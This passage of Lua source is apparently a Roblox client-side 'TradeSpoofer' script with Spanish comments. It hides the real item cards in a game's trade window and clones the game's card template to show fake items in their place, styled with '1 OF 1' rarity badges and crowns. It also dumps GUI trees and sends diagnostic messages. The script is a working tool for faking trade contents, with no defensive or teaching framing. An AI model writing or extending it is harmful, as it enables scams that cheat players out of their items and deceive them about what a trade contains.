        local okTail, tail = pcall(function() return Instance.new("Frame") end)
        if okTail and tail then
            tail.Name = "__ChocolaOneOfOneTail"
            tail.Active = false
            tail.AnchorPoint = Vector2.new(0.5, 0.5)
            tail.Size = UDim2.new(0, 16, 0, 16)
            tail.Position = UDim2.new(0.48, 0, 0.70, 0)
            tail.Rotation = 45
            tail.BackgroundColor3 = Color3.fromRGB(198, 28, 44)
            tail.BorderSizePixel = 0
            tail.Visible = false
            tail.ZIndex = 29
            tail.Parent = spacer
            nodes.tail = tail
        end

        local okBadge, badge = pcall(function() return Instance.new("Frame") end)
        if okBadge and badge then
            badge.Name = "__ChocolaOneOfOneBadge"
            badge.Active = false
            badge.BackgroundColor3 = BADGE_RED
            badge.BorderSizePixel = 0
            badge.Size = UDim2.new(0.56, 0, 0.185, 0)
            badge.Position = UDim2.new(0.46, 0, 0.54, 0)
            badge.Visible = false
            badge.ZIndex = 30
            badge.Parent = spacer
            local corner = Instance.new("UICorner")
            corner.CornerRadius = UDim.new(0, 2)
            corner.Parent = badge
            local bstroke = Instance.new("UIStroke")
            bstroke.Color = Color3.fromRGB(255, 150, 160)
            bstroke.Thickness = 1
            bstroke.Transparency = 0.35
            bstroke.Parent = badge
            local btext = Instance.new("TextLabel")
            btext.Name = "Label"
            btext.Active = false
            btext.BackgroundTransparency = 1
            btext.Position = UDim2.new(0, 2, 0, 0)
            btext.Size = UDim2.new(1, -4, 1, 0)
            btext.Text = "1 OF 1"
            btext.Font = Enum.Font.GothamBlack
            btext.TextScaled = true
            btext.TextColor3 = Color3.fromRGB(255, 255, 255)
            btext.TextStrokeColor3 = Color3.fromRGB(118, 8, 22)
            btext.TextStrokeTransparency = 0.35
            btext.TextXAlignment = Enum.TextXAlignment.Center
            btext.TextYAlignment = Enum.TextYAlignment.Center
            btext.ZIndex = 31
            btext.Parent = badge
            local tc = Instance.new("UITextSizeConstraint")
            tc.MaxTextSize = 20
            tc.MinTextSize = 10
            tc.Parent = btext
            nodes.badge = badge
            nodes.badgeLabel = btext
            nodes.corner = corner
            nodes.badgeStroke = bstroke
            nodes.badgeTextConstraint = tc
        end

        local okCrown, crown = pcall(function() return Instance.new("Frame") end)
        if okCrown and crown then
            crown.Name = "__ChocolaOneOfOneCrown"
            crown.Active = false
            crown.BackgroundTransparency = 1
            crown.BorderSizePixel = 0
            crown.Size = UDim2.new(0, 30, 0, 26)
            crown.Position = UDim2.new(0.045, 0, 0.67, 0)
            crown.Visible = false
            crown.ZIndex = 30
            crown.ClipsDescendants = false
            crown.Parent = spacer

            local function addDiamond(cx, cy, size, z)
                local d = MakeCrownPiece(crown, "Frame", UDim2.fromOffset(cx, cy), UDim2.fromOffset(size, size), GOLD, z, false)
                if d then
                    d.AnchorPoint = Vector2.new(0.5, 0.5)
                    d.Rotation = 45
                end
                return d
            end
            local function addBall(cx, cy, size, z)
                local b = MakeCrownPiece(crown, "Frame", UDim2.fromOffset(cx, cy), UDim2.fromOffset(size, size), GOLD_LIGHT, z, true)
                if b then b.AnchorPoint = Vector2.new(0.5, 0.5) end
                return b
            end
            addDiamond(7, 12.5, 10, 31)
            addDiamond(15, 10, 11, 31)
            addDiamond(23, 12.5, 10, 31)
            addBall(7, 5.0, 5, 32)
            addBall(15, 2.4, 5.5, 32)
            addBall(23, 5.0, 5, 32)
            MakeCrownPiece(crown, "Frame", UDim2.fromOffset(1, 17), UDim2.fromOffset(28, 7), GOLD, 33, false)
            nodes.crown = crown
        end
        st.o1fNodes = nodes
        return nodes
    end

    local function CaptureOneOfOneOrig(st)
        if st.styleOrig then return st.styleOrig end
        local spacer = st.spacer
        if not spacer then return nil end
        local stroke = nil
        for _, ch in ipairs(spacer:GetChildren()) do
            if ch:IsA("UIStroke") then stroke = ch; break end
        end
        local starburst = nil
        for _, ch in ipairs(spacer:GetChildren()) do
            if ch:IsA("GuiObject") then
                local low = string.lower(ch.Name)
                if low:find("star", 1, true) or low:find("burst", 1, true) then
                    starburst = ch
                    break
                end
            end
        end
        local orig = {
            spacerBg = spacer.BackgroundColor3,
            strokeRef = stroke,
            strokeColor = stroke and stroke.Color or nil,
            strokeThickness = stroke and stroke.Thickness or nil,
            strokeTransparency = stroke and stroke.Transparency or nil,
            strokeEnabled = stroke and stroke.Enabled or nil,
            starburstRef = starburst,
            starburstImageColor = (starburst and starburst:IsA("ImageLabel")) and starburst.ImageColor3 or nil,
            starburstBgColor = (starburst and not starburst:IsA("ImageLabel")) and starburst.BackgroundColor3 or nil,
            starburstVisible = starburst and starburst.Visible or nil,
            titleColor = st.title and st.title.TextColor3 or nil,
            titleStrokeColor = st.title and st.title.TextStrokeColor3 or nil,
            titleStrokeTransparency = st.title and st.title.TextStrokeTransparency or nil,
            cashColor = st.cash and st.cash.TextColor3 or nil,
            cashStrokeColor = st.cash and st.cash.TextStrokeColor3 or nil,
            cashStrokeTransparency = st.cash and st.cash.TextStrokeTransparency or nil,
        }
        if not stroke then
            local okStroke, newStroke = pcall(function() return Instance.new("UIStroke") end)
            if okStroke and newStroke then
                newStroke.Name = "__ChocolaOneOfOneStroke"
                newStroke.Enabled = false
                newStroke.Parent = spacer
                st.o1fStroke = newStroke
                orig.ownStroke = newStroke
            end
        end
        st.styleOrig = orig
        return orig
    end

    local function ApplyOneOfOneStyle(st, visual)
        if not st or not st.spacer or not st.spacer.Parent then return end
        local orig = CaptureOneOfOneOrig(st)
        if not orig then return end
        local on = visual.oneOfOne == true
        local nodes = EnsureOneOfOneNodes(st)
        if not on then
            if orig.ownStroke then
                pcall(function() orig.ownStroke.Enabled = false end)
            elseif orig.strokeRef then
                pcall(function()
                    orig.strokeRef.Color = orig.strokeColor
                    orig.strokeRef.Thickness = orig.strokeThickness
                    orig.strokeRef.Transparency = orig.strokeTransparency
                    orig.strokeRef.Enabled = orig.strokeEnabled
                end)
            end
            pcall(function() st.spacer.BackgroundColor3 = orig.spacerBg end)
            if orig.starburstRef then
                pcall(function()
                    orig.starburstRef.Visible = orig.starburstVisible
                    if orig.starburstImageColor and orig.starburstRef:IsA("ImageLabel") then
                        orig.starburstRef.ImageColor3 = orig.starburstImageColor
                    elseif orig.starburstBgColor and not orig.starburstRef:IsA("ImageLabel") then
                        orig.starburstRef.BackgroundColor3 = orig.starburstBgColor
                    end
                end)
            end
            if st.title then
                pcall(function()
                    st.title.TextColor3 = orig.titleColor
                    st.title.TextStrokeColor3 = orig.titleStrokeColor
                    st.title.TextStrokeTransparency = orig.titleStrokeTransparency
                end)
            end
            if st.cash then
                pcall(function()
                    st.cash.TextColor3 = orig.cashColor
                    st.cash.TextStrokeColor3 = orig.cashStrokeColor
                    st.cash.TextStrokeTransparency = orig.cashStrokeTransparency
                end)
            end
            if nodes then
                if nodes.badge then nodes.badge.Visible = false end
                if nodes.crown then nodes.crown.Visible = false end
                if nodes.tail then nodes.tail.Visible = false end
            end
            return
        end
        pcall(function() st.spacer.BackgroundColor3 = Color3.fromRGB(198, 45, 54) end)
        if orig.ownStroke then
            pcall(function()
                orig.ownStroke.Enabled = true
                orig.ownStroke.Color = Color3.fromRGB(255, 200, 48)
                orig.ownStroke.Thickness = 2.5
                orig.ownStroke.Transparency = 0
            end)
        elseif orig.strokeRef then
            pcall(function()
                orig.strokeRef.Enabled = true
                orig.strokeRef.Color = Color3.fromRGB(255, 200, 48)
                orig.strokeRef.Thickness = 2.5
                orig.strokeRef.Transparency = 0
            end)
        end
        if orig.starburstRef then
            pcall(function()
                orig.starburstRef.Visible = true
                if orig.starburstRef:IsA("ImageLabel") then
                    orig.starburstRef.ImageColor3 = Color3.fromRGB(255, 140, 112)
                else
                    orig.starburstRef.BackgroundColor3 = Color3.fromRGB(255, 140, 112)
                end
            end)
        end
        if st.title then
            pcall(function()
                st.title.TextColor3 = Color3.fromRGB(255, 255, 255)
                st.title.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
                st.title.TextStrokeTransparency = 0
            end)
        end
        if st.cash then
            pcall(function()
                st.cash.TextColor3 = Color3.fromRGB(255, 255, 255)
                st.cash.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
                st.cash.TextStrokeTransparency = 0
            end)
        end
        if nodes then
            if nodes.badge then nodes.badge.Visible = true end
            if nodes.crown then nodes.crown.Visible = true end
            if nodes.tail then nodes.tail.Visible = true end
        end
    end

    local function EnsureCard(parts, visual)
        local st = EnsureCardState(parts)
        if st.title and st.title.Parent then
            local expectedTitle = API.GetDisplayName(visual.name)
            if st.title.Text ~= expectedTitle then st.title.Text = expectedTitle end
        end
        if st.cash and st.cash.Parent then
            local mutationArg = visual.mutation ~= "" and visual.mutation or "None"
            local expectedCash = visual.price ~= "" and visual.price
                or API.PriceText(visual.name, mutationArg, visual.traits)
            if st.cash.Text ~= expectedCash then st.cash.Text = expectedCash end
        end
        RefreshTraits(st, visual)
        if parts.frame:GetAttribute(ATTR_SPOOF) == true then
            ApplyOneOfOneStyle(st, visual)
        end
        MountCardVisual(st, visual)
        if tip.boundCard == parts.frame then
            RefreshTooltipContent()
        end
        return st
    end

    local function RestoreCard(st)
        if not st then return end
        st.pendingKey = nil
        st.pendingAt = 0
        st.mountedKey = nil
        local vp = st.viewport
        if vp and vp.Parent then
            for _, child in ipairs(vp:GetChildren()) do
                pcall(function() child:Destroy() end)
            end
            if st.backup then
                for _, child in ipairs(st.backup:GetChildren()) do
                    pcall(function() child.Parent = vp end)
                end
            end
        end
        if st.backup then
            pcall(function() st.backup:Destroy() end)
            st.backup = nil
        end
        if st.title and st.title.Parent and st.origTitle ~= nil then
            pcall(function() st.title.Text = st.origTitle end)
        end
        if st.cash and st.cash.Parent and st.origCash ~= nil then
            pcall(function() st.cash.Text = st.origCash end)
        end
        for _, clone in ipairs(st.traitClones or {}) do
            pcall(function() clone:Destroy() end)
        end
        st.traitClones = {}
        for child in pairs(st.hiddenTraits or {}) do
            if child and child.Parent then
                pcall(function() child.Visible = true end)
            end
        end
        st.hiddenTraits = {}
        if st.traits and st.traits.Parent and st.origTraitsVisible ~= nil then
            pcall(function() st.traits.Visible = st.origTraitsVisible end)
        end
        st.traitsSig = nil
        if st.titleConn then pcall(function() st.titleConn:Disconnect() end); st.titleConn = nil end
        if st.cashConn then pcall(function() st.cashConn:Disconnect() end); st.cashConn = nil end
    end

    local function DisposeCardOwned(st)
        if not st then return end
        st.pendingKey = nil
        st.pendingAt = 0
        st.mountedKey = nil
        if st.titleConn then pcall(function() st.titleConn:Disconnect() end); st.titleConn = nil end
        if st.cashConn then pcall(function() st.cashConn:Disconnect() end); st.cashConn = nil end
        for _, clone in ipairs(st.traitClones or {}) do
            pcall(function() clone:Destroy() end)
        end
        st.traitClones = {}
        if st.backup then
            pcall(function() st.backup:Destroy() end)
            st.backup = nil
        end
    end

    local function SetRealVisible(frame, visible)
        if frame and frame.Parent then
            pcall(function() frame.Visible = visible end)
        end
    end

    local function HideRealCard(frame)
        if not frame then return end
        if hiddenReal[frame] == nil then
            local ok, vis = pcall(function() return frame.Visible end)
            hiddenReal[frame] = ok and vis or true
        end
        pcall(function() frame.Visible = false end)
    end

    local function RestoreHiddenReal()
        for frame, orig in pairs(hiddenReal) do
            SetRealVisible(frame, orig)
        end
        hiddenReal = {}
    end

    local function ReleaseMorph()
        if not morphFrame then return end
        local frame = morphFrame
        local st = cards[frame]
        if st then
            RestoreCard(st)
            cards[frame] = nil
        end
        if morphOrigVisible ~= nil then SetRealVisible(frame, morphOrigVisible) end
        morphFrame = nil
        morphOrigVisible = nil
    end

    local function DestroySpoofCardEntry(entry)
        if not entry then return end
        local frame = entry.frame
        if frame then
            UnbindCardTooltip(frame)
            local st = entry.st or cards[frame]
            if st then DisposeCardOwned(st) end
            cards[frame] = nil
            cardVisuals[frame] = nil
            pcall(function() frame:Destroy() end)
        end
    end

    local function DestroySpoofCards()
        for _, entry in pairs(spoof.cards or {}) do
            DestroySpoofCardEntry(entry)
        end
        spoof.cards = {}
    end

    local function DestroyOwnedContainerOnly()
        local ow = spoof.ownedContainer
        spoof.ownedContainer = nil
        spoof.container = nil
        spoof.templateSource = nil
        if ow then pcall(function() ow:Destroy() end) end
    end

    local function RestoreHiddenNative()
        for frame, orig in pairs(hiddenNative) do
            SetRealVisible(frame, orig)
        end
        hiddenNative = {}
    end

    local function HideNativeScroll(frame)
        if not frame or IsSpoofFrame(frame) then return end
        if spoof.ownedContainer and frame == spoof.ownedContainer then return end
        if hiddenNative[frame] == nil then
            local ok, vis = pcall(function() return frame.Visible end)
            hiddenNative[frame] = ok and vis or true
        end
        pcall(function() frame.Visible = false end)
    end

    local function IsInsideOwnedContainer(node)
        local ow = spoof.ownedContainer
        if not ow or not node then return false end
        local ok, res = pcall(function() return node == ow or node:IsDescendantOf(ow) end)
        return ok and res or false
    end

    local function HideAllNativeOtherScrolls(other)
        if not other then return end
        local currentSet = {}
        for _, d in ipairs(other:GetDescendants()) do
            if d:IsA("ScrollingFrame") and not IsInsideOwnedContainer(d) and not IsSpoofFrame(d) then
                currentSet[d] = true
                HideNativeScroll(d)
            end
        end
        for frame, orig in pairs(hiddenNative) do
            if not currentSet[frame] or not frame.Parent then
                SetRealVisible(frame, orig)
                hiddenNative[frame] = nil
            end
        end
    end

    local function CleanupVisuals()
        ReleaseMorph()
        RestoreHiddenReal()
        RestoreHiddenNative()
        DestroySpoofCards()
        DestroyOwnedContainerOnly()
        EXT._lastScanSig = nil
        EXT._modeLog = nil
        EXT._targetLog = nil
        EXT._cardLog = nil
        EXT._errorLog = nil
        EXT._metaDumped = nil
    end

    -- ── ÁRBOL Y METADATOS DE DIAGNÓSTICO ─────────────────────
    local function NodeLabel(node)
        local bits = { node.Name .. " [" .. node.ClassName .. "]" }
        if node:IsA("GuiObject") then
            pcall(function()
                bits[#bits + 1] = node.Visible and "V" or "h"
            end)
            local keyNames = {
                Your = true, Other = true, ScrollingFrame = true, Template = true,
                Spacer = true, YourSign = true, OtherSign = true, ReadyButton = true,
                Cancel = true, Title = true, Cash = true, Traits = true, ViewportFrame = true,
            }
            if keyNames[node.Name] then
                pcall(function()
                    bits[#bits + 1] = "size=" .. tostring(node.Size)
                    bits[#bits + 1] = "pos=" .. tostring(node.Position)
                end)
            end
        end
        if node:IsA("TextLabel") or node:IsA("TextButton") then
            local okT, txt = pcall(function() return node.Text end)
            if okT and txt and txt ~= "" then
                bits[#bits + 1] = "text=\"" .. tostring(txt):sub(1, 24) .. "\""
            end
        end
        return table.concat(bits, " ")
    end

    local function DumpTree(root, maxDepth, maxLines)
        if not root then
            print("[TradeSpoofer] (nodo inexistente)")
            return
        end
        local lines = {}
        local function walk(node, depth)
            if #lines >= maxLines or depth > maxDepth then return end
            lines[#lines + 1] = string.rep("  ", depth) .. NodeLabel(node)
            for _, ch in ipairs(node:GetChildren()) do
                if #lines >= maxLines then return end
                if not IsSpoofFrame(ch) then walk(ch, depth + 1) end
            end
        end
        walk(root, 0)
        if #lines >= maxLines then lines[#lines + 1] = "... (cortado)" end
        print("[TradeSpoofer] " .. table.concat(lines, "\n"))
    end

    local function DumpCardMetadata(card, label)
        if not card then return end
        local lines = {}
        local function addNode(node, depth)
            if #lines >= 30 then return end
            local attrs = nil
            pcall(function() attrs = node:GetAttributes() end)
            local attrParts = {}
            if type(attrs) == "table" then
                for k, v in pairs(attrs) do
                    local s
                    if type(v) == "table" then s = "{table}"
                    elseif type(v) == "string" then s = "\"" .. v .. "\""
                    else s = tostring(v) end
                    if #s > 60 then s = s:sub(1, 60) .. "..." end
                    attrParts[#attrParts + 1] = tostring(k) .. "=" .. s
                end
                table.sort(attrParts)
            end
            local tags = {}
            if CollectionService then
                pcall(function() tags = CollectionService:GetTags(node) end)
            end
            local extra = ""
            if #attrParts > 0 then extra = extra .. " attrs{" .. table.concat(attrParts, "; ") .. "}" end
            if type(tags) == "table" and #tags > 0 then extra = extra .. " tags{" .. table.concat(tags, ",") .. "}" end
            if extra ~= "" then
                lines[#lines + 1] = string.rep("  ", depth) .. node.Name
                    .. " [" .. node.ClassName .. "]" .. extra
            end
            if depth < 3 then
                for _, ch in ipairs(node:GetChildren()) do addNode(ch, depth + 1) end
            end
        end
        addNode(card, 0)
        if #lines > 0 then
            print("[TradeSpoofer] META " .. tostring(label) .. ":\n" .. table.concat(lines, "\n"))
        else
            print("[TradeSpoofer] META " .. tostring(label) .. ": sin atributos/tags")
        end
    end

    local function DumpTradeDebug(inner)
        local your = inner:FindFirstChild("Your")
        local other = inner:FindFirstChild("Other")
        print("[TradeSpoofer] === ARBOL inner (depth 2) ===")
        DumpTree(inner, 2, 80)
        print("[TradeSpoofer] === ARBOL Your ===")
        DumpTree(your, 2, 40)
        print("[TradeSpoofer] === ARBOL Other ===")
        DumpTree(other, 3, 40)
        local yourScroll = your and your:FindFirstChild("ScrollingFrame")
        if yourScroll then
            print("[TradeSpoofer] === ARBOL Your.ScrollingFrame ===")
            DumpTree(yourScroll, 2, 40)
            local tmpl = yourScroll:FindFirstChild("Template")
            if tmpl then
                print("[TradeSpoofer] === ARBOL Template ===")
                DumpTree(tmpl, 3, 40)
                DumpCardMetadata(tmpl, "Template Your.ScrollingFrame")
            end
        end
        local osc = other and other:FindFirstChild("ScrollingFrame")
        if osc then
            print("[TradeSpoofer] === ARBOL Other.ScrollingFrame ===")
            DumpTree(osc, 2, 30)
            local tmpl2 = osc:FindFirstChild("Template")
            if tmpl2 then DumpCardMetadata(tmpl2, "Template Other.ScrollingFrame") end
        end
        print("[TradeSpoofer] === ARBOL OtherSign ===")
        DumpTree(inner:FindFirstChild("OtherSign"), 2, 20)
    end

    -- ── CONTENEDOR Y TARJETAS PROPIAS EN OTHER ───────────────
    local diagTradeDone = false
    local diagGuiConn = nil
    local diagGuiCount = 0

    local function DumpNodeAttrs(node, out)
        if not node then return end
        local attrs = nil
        pcall(function() attrs = node:GetAttributes() end)
        if type(attrs) == "table" then
            for k, v in pairs(attrs) do
                local s = type(v) == "table" and "{table}" or tostring(v)
                if #s > 50 then s = s:sub(1, 50) end
                out[#out + 1] = node.Name .. "." .. tostring(k) .. "=" .. s
            end
        end
        local tags = {}
        if CollectionService then pcall(function() tags = CollectionService:GetTags(node) end) end
        if type(tags) == "table" then
            for _, t in ipairs(tags) do out[#out + 1] = node.Name .. "#tag:" .. tostring(t) end
        end
    end

    local function StartDiagGuiWatch()
        if diagGuiConn then return end
        local pg = LocalPlayer:FindFirstChild("PlayerGui")
        if not pg then return end
        pcall(function()
            diagGuiConn = pg.DescendantAdded:Connect(function(d)
                if diagGuiCount >= 45 then return end
                if IsSpoofFrame(d) or IsInsideOwnedContainer(d) then return end
                local okN, fn = pcall(function() return d:GetFullName() end)
                if not okN or not fn then return end
                if fn:find("__Chocola", 1, true) then return end
                if d:IsA("ScreenGui") then
                    diagGuiCount = diagGuiCount + 1
                    SendDiag("dbg_guiadd", "SCREEN " .. fn, 2)
                elseif d:IsA("TextLabel") or d:IsA("TextButton") then
                    local txt = ""
                    pcall(function() txt = tostring(d.Text) end)
                    if txt ~= "" then
                        diagGuiCount = diagGuiCount + 1
                        SendDiag("dbg_guiadd", fn .. "[" .. d.ClassName .. "] text=\"" .. txt:sub(1, 35) .. "\"", 2)
                    end
                elseif d:IsA("ImageLabel") or d:IsA("ImageButton") then
                    local low = string.lower(d.Name)
                    if low:find("exist", 1, true) or low:find("cube", 1, true) or low:find("crown", 1, true)
                        or low:find("one", 1, true) or low:find("badge", 1, true) then
                        diagGuiCount = diagGuiCount + 1
                        SendDiag("dbg_guiadd", fn .. "[" .. d.ClassName .. "] img=" .. tostring(d.Image):sub(1, 80), 2)
                    end
                end
            end)
        end)
    end

    local function RunTradeDiagnostics(inner)
        if diagTradeDone then return end
        diagTradeDone = true
        StartDiagGuiWatch()
        local pg = LocalPlayer:FindFirstChild("PlayerGui")
        if pg then
            local sgs = {}
            for _, ch in ipairs(pg:GetChildren()) do
                if ch:IsA("ScreenGui") then
                    sgs[#sgs + 1] = ch.Name .. ":" .. tostring(ch.Enabled) .. ":" .. tostring(ch.DisplayOrder)
                end
            end
            SendDiag("dbg_gui", "Guis: " .. table.concat(sgs, ", "), 5)
        end
        local your = inner:FindFirstChild("Your")
        local yscroll = your and your:FindFirstChild("ScrollingFrame")
        if not yscroll then return end
        local cards = GetCardFrames(yscroll)
        if cards[1] then
            local frame = cards[1].frame
            local attrs = {}
            DumpNodeAttrs(frame, attrs)
            for _, d in ipairs(frame:GetDescendants()) do DumpNodeAttrs(d, attrs) end
            SendDiag("dbg_card", "YOURCARD " .. frame.Name .. " attrs: " .. table.concat(attrs, ", "), 5)
            local names = {}
            local function walk(node, depth, limit)
                if depth > limit or #names > 110 then return end
                names[#names + 1] = string.rep("-", depth) .. node.Name .. "[" .. node.ClassName .. "]"
                for _, ch in ipairs(node:GetChildren()) do walk(ch, depth + 1, limit) end
            end
            walk(frame, 0, 4)
            SendDiag("dbg_card", "TREE YourCard: " .. table.concat(names, " "), 9)
        end
        local tmpl = yscroll:FindFirstChild("Template")
        if tmpl then
            local attrs2 = {}
            DumpNodeAttrs(tmpl, attrs2)
            for _, d in ipairs(tmpl:GetDescendants()) do DumpNodeAttrs(d, attrs2) end
            SendDiag("dbg_card", "TEMPLATE attrs: " .. table.concat(attrs2, ", "), 4)
            local names2 = {}
            local function walk2(node, depth)
                if depth > 4 or #names2 > 90 then return end
                names2[#names2 + 1] = string.rep("-", depth) .. node.Name .. "[" .. node.ClassName .. "]"
                for _, ch in ipairs(node:GetChildren()) do walk2(ch, depth + 1) end
            end
            walk2(tmpl, 0)
            SendDiag("dbg_card", "TREE Template: " .. table.concat(names2, " "), 7)
        end
    end

    local function CloneScrollFromYour(inner, other)
        local your = inner:FindFirstChild("Your")
        local source = nil
        if your then
            source = your:FindFirstChild("ScrollingFrame")
            if not source then
                for _, d in ipairs(your:GetDescendants()) do
                    if d:IsA("ScrollingFrame") then source = d; break end
                end
            end
        end
        local clone = nil
        if source and source:IsA("ScrollingFrame") then
            local ok, c = pcall(function() return source:Clone() end)
            if ok and c then
                for _, ch in ipairs(c:GetChildren()) do
                    if ch:IsA("GuiObject") and ch.Name ~= "Template" then
                        pcall(function() ch:Destroy() end)
                    elseif ch:IsA("GuiObject") and ch.Name == "Template" then
                        pcall(function() ch.Visible = false end)
                    end
                end
                pcall(function() c.Name = CONTAINER_NAME end)
                pcall(function() c.Visible = true end)
                pcall(function() c.AutomaticCanvasSize = Enum.AutomaticSize.Y end)
                pcall(function() c:SetAttribute(ATTR_OWNED, true) end)
                c.Parent = other
                if c.Parent == other then clone = c end
            end
        end
        if clone then
            print("[TradeSpoofer] contenedor creado desde " .. source:GetFullName())
            return clone
        end
        local okNew, c = pcall(function() return Instance.new("ScrollingFrame") end)
        if okNew and c then
            c.Name = CONTAINER_NAME
            c.BackgroundTransparency = 1
            c.BorderSizePixel = 0
            c.Size = UDim2.new(0.55, -16, 0.55, 0)
            c.Position = UDim2.new(0.03, 0, 0.24, 0)
            c.CanvasSize = UDim2.new(0, 0, 0, 240)
            pcall(function() c.AutomaticCanvasSize = Enum.AutomaticSize.Y end)
            pcall(function() c.ScrollBarThickness = 3 end)
            local layout = Instance.new("UIListLayout")
            layout.SortOrder = Enum.SortOrder.LayoutOrder
            layout.Padding = UDim.new(0, 4)
            layout.Parent = c
            pcall(function() c:SetAttribute(ATTR_OWNED, true) end)
            c.Parent = other
            if c.Parent == other then
                print("[TradeSpoofer] contenedor fallback creado en Other")
                return c
            end
            pcall(function() c:Destroy() end)
        end
        return nil
    end

    local function ResolveTemplate(inner, other, container)
        local candidates = {}
        local function add(node)
            if node and node:IsA("GuiObject") then candidates[#candidates + 1] = node end
        end
        if container then add(container:FindFirstChild("Template")) end
        local osc = other and other:FindFirstChild("ScrollingFrame")
        if osc then add(osc:FindFirstChild("Template")) end
        local your = inner and inner:FindFirstChild("Your")
        local ysc = your and your:FindFirstChild("ScrollingFrame")
        if ysc then add(ysc:FindFirstChild("Template")) end
        for _, d in ipairs(inner:GetDescendants()) do
            if d.Name == "Template" and d:IsA("GuiObject") and not IsSpoofFrame(d) then add(d) end
        end
        for _, cand in ipairs(candidates) do
            if cand and cand.Parent and not IsSpoofFrame(cand) and GetPartsLoose(cand) then
                return cand
            end
        end
        return nil
    end

    local function EnsureContainer(inner, other)
        if spoof.ownedContainer and spoof.ownedContainer.Parent == other then
            spoof.container = spoof.ownedContainer
            return spoof.ownedContainer
        end
        DestroySpoofCards()
        DestroyOwnedContainerOnly()
        local created = CloneScrollFromYour(inner, other)
        if created then
            spoof.ownedContainer = created
            spoof.container = created
            DebugEvent("contenedor propio creado en Other: " .. created.Name)
            return created
        end
        return nil
    end

    local function CreateSpoofCard(container, template, index)
        local ok, frame = pcall(function() return template:Clone() end)
        if not ok or not frame then return nil end
        pcall(function() frame.Name = SPOOF_CARD_NAME end)
        pcall(function() frame.Visible = true end)
        pcall(function() frame.LayoutOrder = index end)
        pcall(function() frame:SetAttribute(ATTR_SPOOF, true) end)
        local okParent, _ = pcall(function() frame.Parent = container end)
        if not okParent or frame.Parent ~= container then
            pcall(function() frame:Destroy() end)
            return nil
        end
        local parts = ReadPartsFrom(frame) or GetPartsLoose(frame)
        if not parts then
            pcall(function() frame:Destroy() end)
            return nil
        end
        parts.frame = frame
        if parts.spacer then
            pcall(function()
                if parts.spacer:IsA("GuiButton") then parts.spacer.Active = false end
            end)
        end
        local entry = { frame = frame, parts = parts, st = nil, visual = nil, index = index }
        spoof.cards[index] = entry
        EXT._mountLog = nil
        return entry
    end

    local function EnsureSpoofCards(container, template, items)
        if spoof.templateSource ~= template then
            DestroySpoofCards()
            spoof.templateSource = template
        end
        local wanted = {}
        local okAll = true
        for index = 1, #items do
            local item = items[index]
            wanted[index] = true
            local entry = spoof.cards[index]
            if entry and (not entry.frame or not entry.frame.Parent or entry.frame.Parent ~= container
                or entry.frame:GetAttribute(ATTR_SPOOF) ~= true) then
                DestroySpoofCardEntry(entry)
                spoof.cards[index] = nil
                entry = nil
            end
            if not entry then
                entry = CreateSpoofCard(container, template, index)
                if entry then
                    BindTooltip(entry.frame)
                    if not EXT._metaDumped then
                        EXT._metaDumped = true
                        DumpCardMetadata(entry.frame, "SpoofCard clonada")
                    end
                end
            end
            if not entry or not entry.parts then
                okAll = false
            else
                pcall(function() entry.frame.LayoutOrder = index end)
                pcall(function() entry.frame.Visible = true end)
                entry.index = index
                entry.visual = item
                cardVisuals[entry.frame] = item
                local st = EnsureCard(entry.parts, item)
                entry.st = st
                if tip.boundCard == entry.frame then
                    RefreshTooltipContent()
                    if tip.pinned then ShowTooltip() end
                end
            end
        end
        for index, entry in pairs(spoof.cards) do
            if type(index) == "number" and not wanted[index] then
                DestroySpoofCardEntry(entry)
                spoof.cards[index] = nil
            end
        end
        return okAll
    end

    local hookedInner = nil
    local innerAddedConn = nil
    local innerRemovedConn = nil

    local function UnhookInner()
        if innerAddedConn then pcall(function() innerAddedConn:Disconnect() end) end
        if innerRemovedConn then pcall(function() innerRemovedConn:Disconnect() end) end
        innerAddedConn = nil
        innerRemovedConn = nil
        hookedInner = nil
    end

    local function EnsureTreeHook(inner)
        if hookedInner == inner and innerAddedConn then return end
        UnhookInner()
        if not inner then return end
        hookedInner = inner
        pcall(function()
            innerAddedConn = inner.DescendantAdded:Connect(function()
                if EXT.active then TriggerSync() end
            end)
        end)
        pcall(function()
            innerRemovedConn = inner.DescendantRemoved:Connect(function()
                if EXT.active then TriggerSync() end
            end)
        end)
    end

    SyncNow = function()
        local sg, inner = FindTradeRoot()
        local visible = inner ~= nil and TradeVisible(sg, inner)
        if EXT.active and not visible then
            local hasVisual = next(spoof.cards or {}) ~= nil or spoof.ownedContainer ~= nil
                or next(hiddenReal) ~= nil or next(hiddenNative) ~= nil or tip.boundCard ~= nil
            if hasVisual then CleanupVisuals() end
            local now = tick()
            if not EXT._lastHiddenLog or now - EXT._lastHiddenLog > 3 then
                EXT._lastHiddenLog = now
                DebugEvent("trade no visible sg=" .. tostring(sg and sg.Name)
                    .. " inner=" .. tostring(inner and inner.Name)
                    .. " sgEnabled=" .. tostring(sg and sg.Enabled)
                    .. " innerVisible=" .. tostring(inner and inner.Visible)
                    .. " IsTrading=" .. tostring(LocalPlayer:GetAttribute("IsTrading")))
            end
        elseif EXT.active and inner and visible then
            EXT._lastHiddenLog = nil
            EnsureTreeHook(inner)
            if not EXT._treeDumped then
                EXT._treeDumped = true
                DumpTradeDebug(inner)
                RunTradeDiagnostics(inner)
                DebugEvent("Arbol Trade impreso en consola")
            end
            local other = inner:FindFirstChild("Other")
            if not other then
                if next(spoof.cards or {}) ~= nil or spoof.ownedContainer ~= nil
                    or next(hiddenReal) ~= nil or next(hiddenNative) ~= nil then
                    CleanupVisuals()
                end
                if not EXT._noOtherLogged then
                    EXT._noOtherLogged = true
                    local names = {}
                    for _, ch in ipairs(inner:GetChildren()) do names[#names + 1] = ch.Name end
                    DebugEvent("No encontre Other. Hijos: " .. table.concat(names, ", "))
                end
                return
            end
            EXT._noOtherLogged = nil
            local items = EXT.items or {}
            if #items == 0 then
                CleanupVisuals()
                return
            end

            local realCards = GetCardFrames(other)
            local realSet = {}
            for _, parts in ipairs(realCards) do
                realSet[parts.frame] = true
                HideRealCard(parts.frame)
            end
            for frame, orig in pairs(hiddenReal) do
                if not realSet[frame] or not frame.Parent then
                    SetRealVisible(frame, orig)
                    hiddenReal[frame] = nil
                end
            end
            HideAllNativeOtherScrolls(other)

            local container = EnsureContainer(inner, other)
            if not container then
                LogOnce("_errorLog", "sin contenedor para tarjetas spoof en Other")
                return
            end
            HideAllNativeOtherScrolls(other)
            local template = ResolveTemplate(inner, other, container)
            if not template then
                LogOnce("_errorLog", "sin Template de tarjeta para clonar")
                return
            end
            local okAll = EnsureSpoofCards(container, template, items)
